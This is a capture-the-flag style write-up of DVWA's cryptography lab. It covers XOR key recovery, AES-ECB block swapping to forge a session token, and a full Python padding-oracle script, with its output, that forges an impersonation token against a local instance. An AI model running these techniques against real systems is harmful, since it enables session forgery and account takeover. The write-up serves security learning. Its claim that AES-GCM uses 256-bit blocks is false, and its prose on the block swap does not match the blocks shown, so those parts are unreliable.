# DVWA - Cryptography

Cryptography is a key area of security and is used to keep secrets secret. When implemented badly these secrets can be leaked or the crypto manipulated to bypass protections. This module will look at three weaknesses, using encoding instead of encryption, using algorithms with known weaknesses, and padding oracle attacks.

## Initial Setup

- Started the web applicaition via Docker
- Set the security level to **Low**.

## Security Level: Low

![alt text](pics/crypt_lowSec1.png)

The objective of the low security level is to decode the intercepted message. We are given access to the system that encodes messages. We will use [CyberChef](https://gchq.github.io/CyberChef/) to break the encryption. The `=` at the end of the encoded message indicates it may be Base64 encoded.

```
# decoded message
dvwa cryptography

#encoded message
ExcUCVQUHRYCEBgGEQkEHxY=
```

![alt text](pics/crypt_lowSec2.png)

Since Base64 on its own did not work; the next one to try is XOR. By XORing the encoded message with the decoded message, we can get the key.

![alt text](pics/crypt_lowSec3.png)

The output looks like it is repeating, so it is most likely the key. Using the repeating part (`wachtwoord`) as the key decrypts the message:

![alt text](pics/crypt_lowSec4.png)

We can now crack the encryption:

![alt text](pics/crypt_lowSec5.png)

## Security Level: Medium

![alt text](pics/crypt_medSec1.png)

On the medium level, we are given three session tokens (one expired admin, one expired user, and one active user) encypted with aes-128-ecb. We are also given the format of the token.

Since AES-128 uses 16-byte blocks, and the token is Hex-encoded, every 32 characters represents one block. Additionally, AES-ECB encrypts each 16-byte block independently; we can swap them between valid tokens without knowing the encryption key, as long as the blocks align with the data fields. By first breaking up the tokens into 32 characters:

```
# Sooty
e287af752ed3f9601befd45726785bd9 # user
b85bb230876912bf3c66e50758b222d0 # ex
837d1e6b16bfae07b776feb7afe57630 # level
5aec34b41499579d3fb6acc8dc92fd5f # bio
cea8743c3b2904de83944d6b19733cdb
48dd16048ed89967c250ab7f00629dba

# Sweep
3061837c4f9debaf19d4539bfa0074c1
b85bb230876912bf3c66e50758b222d0
83f2d277d9e5fb9a951e74bee57c77a3
caeb574f10f349ed839fbfd223903368
873580b2e3e494ace1e9e8035f0e7e07

# Soo
5fec0b1c993f46c8bad8a5c8d9bb9698
174d4b2659239bbc50646e14a70becef
83f2d277d9e5fb9a951e74bee57c77a3
c9acb1f268c06c5e760a9d728e081fab
65e83b9f97e65cb7c7c4b8427bd44abc
16daa00fd8cd0105c97449185be77ef5
```

We can assemble a valid session for sweep by swapping in the `ex` field from Soo and and the `level` field from Soo:

```
3061837c4f9debaf19d4539bfa0074c1 # Sweep
174d4b2659239bbc50646e14a70becef # Soo ex
837d1e6b16bfae07b776feb7afe57630 # Sooty level
caeb574f10f349ed839fbfd223903368
873580b2e3e494ace1e9e8035f0e7e07
```

![alt text](pics/crypt_medSec2.png)

> In this scenario, the data alignment was perfect, which is what allowed the direct copying and pasting of blocks. However, it is more likely that there would be misalignment, and as a result would require padding in order to align the blocks.

## Security Level: High

![alt text](pics/crypt_highSec1.png)

In the High Security level, we have a stolen token from a user, presented as a JSON blob containing a ciphertext (`token`) and an initialization vector (`iv`).We must to submit a token to access the system by first recovering the secret inside the token and then crafting a new token to impersonate another user.

The hint tells us that 'the system is using AES-128-CBC which means it is vulnerable to a padding oracle attack.' Essentially, you systematically manipulate the Initialization Vector (IV) and analyze the server's error responses to deduce the hidden intermediate state of the decryption. You then use this exposed state to calculate a specific new IV that, when combined with the original ciphertext, forces the server to decrypt a forged administrative payload. 

![alt text](pics/crypt_highSec2.png)

This will take forever to brute force, so we will automate the process.

The first step is to intercept the request with Burp.

```
POST /vulnerabilities/cryptography/source/check_token_high.php HTTP/1.1
Host: localhost:4280
Content-Length: 68
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
Content-Type: application/json
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: */*
Origin: http://localhost:4280
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://localhost:4280/vulnerabilities/cryptography/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=49314bb48bd281eda0c95ee554247c31; security=high
Connection: keep-alive

{"token":"MTIzNDU2NzgxMjM0NTY3OEPhQwGVA3q+T2mT+L3Pe5Vg==","iv":"MTIzNDU2NzgxMjM0NTY3OA=="}
```


We then run the following script:

```python
import requests
import base64

# ================= 1. CONFIGURATION =================
URL = "http://localhost:4280/vulnerabilities/cryptography/source/check_token_high.php"

COOKIES = {
    "security": "high", 
    "PHPSESSID": "8fpl93lv0imcfr7g5esd1l153m" 
}

ORIGINAL_IV_B64 = "MTIzNDU2NzgxMjM0NTY3OA=="
ORIGINAL_TOKEN_B64 = "PhQwGVA3q+T2mT+L3Pe5Vg=="
BLOCK_SIZE = 16

# ================= 2. HELPER FUNCTIONS =================
def b64_to_bytes(s):
    return base64.b64decode(s)

def bytes_to_b64(b):
    return base64.b64encode(b).decode()

def xor_bytes(a, b):
    return bytes([x ^ y for x, y in zip(a, b)])

def check_padding(iv_bytes, token_bytes):
    payload = {"iv": bytes_to_b64(iv_bytes), "token": bytes_to_b64(token_bytes)}
    try:
        r = requests.post(URL, json=payload, cookies=COOKIES)
        if '"status":526' in r.text or "Decryption failed" in r.text:
            return False
        return True
    except:
        return False

def decrypt_block(ciphertext):
    print("[*] Starting decryption...")
    intermediate_state = bytearray(BLOCK_SIZE)
    for byte_index in range(BLOCK_SIZE - 1, -1, -1):
        padding_value = BLOCK_SIZE - byte_index
        iv_prefix = bytearray(BLOCK_SIZE)
        for i in range(byte_index + 1, BLOCK_SIZE):
            iv_prefix[i] = intermediate_state[i] ^ padding_value
        found = False
        for guess in range(256):
            iv_prefix[byte_index] = guess
            if check_padding(iv_prefix, ciphertext):
                intermediate_state[byte_index] = guess ^ padding_value
                print(f"    [+] Byte {byte_index} found.")
                found = True
                break
        if not found: return None
    return intermediate_state

# ================= 3. MAIN EXECUTION =================
if __name__ == "__main__":
    token_bytes = b64_to_bytes(ORIGINAL_TOKEN_B64)
    iv_bytes = b64_to_bytes(ORIGINAL_IV_B64)
    
    intermediate = decrypt_block(token_bytes)
    
    if intermediate:
        original_plaintext = xor_bytes(intermediate, iv_bytes)
        print(f"\n[+] Original Plaintext: {original_plaintext.decode()}")

        target_plaintext = b"userid:1" 
        
        # New_IV = Old_IV ^ Old_Plaintext ^ Target_Plaintext
        new_iv = bytearray(iv_bytes)
        for i in range(len(target_plaintext)):
             new_iv[i] = iv_bytes[i] ^ original_plaintext[i] ^ target_plaintext[i]
        
        print("\n--- FORGED ADMIN TOKEN ---")
        print(f"Token: {ORIGINAL_TOKEN_B64}")
        print(f"New IV: {bytes_to_b64(new_iv)}")
        print("--------------------------")
```

```
$ python exploit.py 
[*] Starting decryption...
    [+] Byte 15 found.
    [+] Byte 14 found.
    [+] Byte 13 found.
    [+] Byte 12 found.
    [+] Byte 11 found.
    [+] Byte 10 found.
    [+] Byte 9 found.
    [+] Byte 8 found.
    [+] Byte 7 found.
    [+] Byte 6 found.
    [+] Byte 5 found.
    [+] Byte 4 found.
    [+] Byte 3 found.
    [+] Byte 2 found.
    [+] Byte 1 found.
    [+] Byte 0 found.

[+] Original Plaintext: userid:2

--- FORGED ADMIN TOKEN ---
Token: PhQwGVA3q+T2mT+L3Pe5Vg==
New IV: MTIzNDU2NzsxMjM0NTY3OA==
--------------------------
```

![alt text](pics/crypt_highSec3.png)

## Security Level: Impossible

The system now uses AES-GCM; 256 bit blocks rather than 128 bit blocks are used, and a unique IV used for every message. With the current state of technology, this is secure.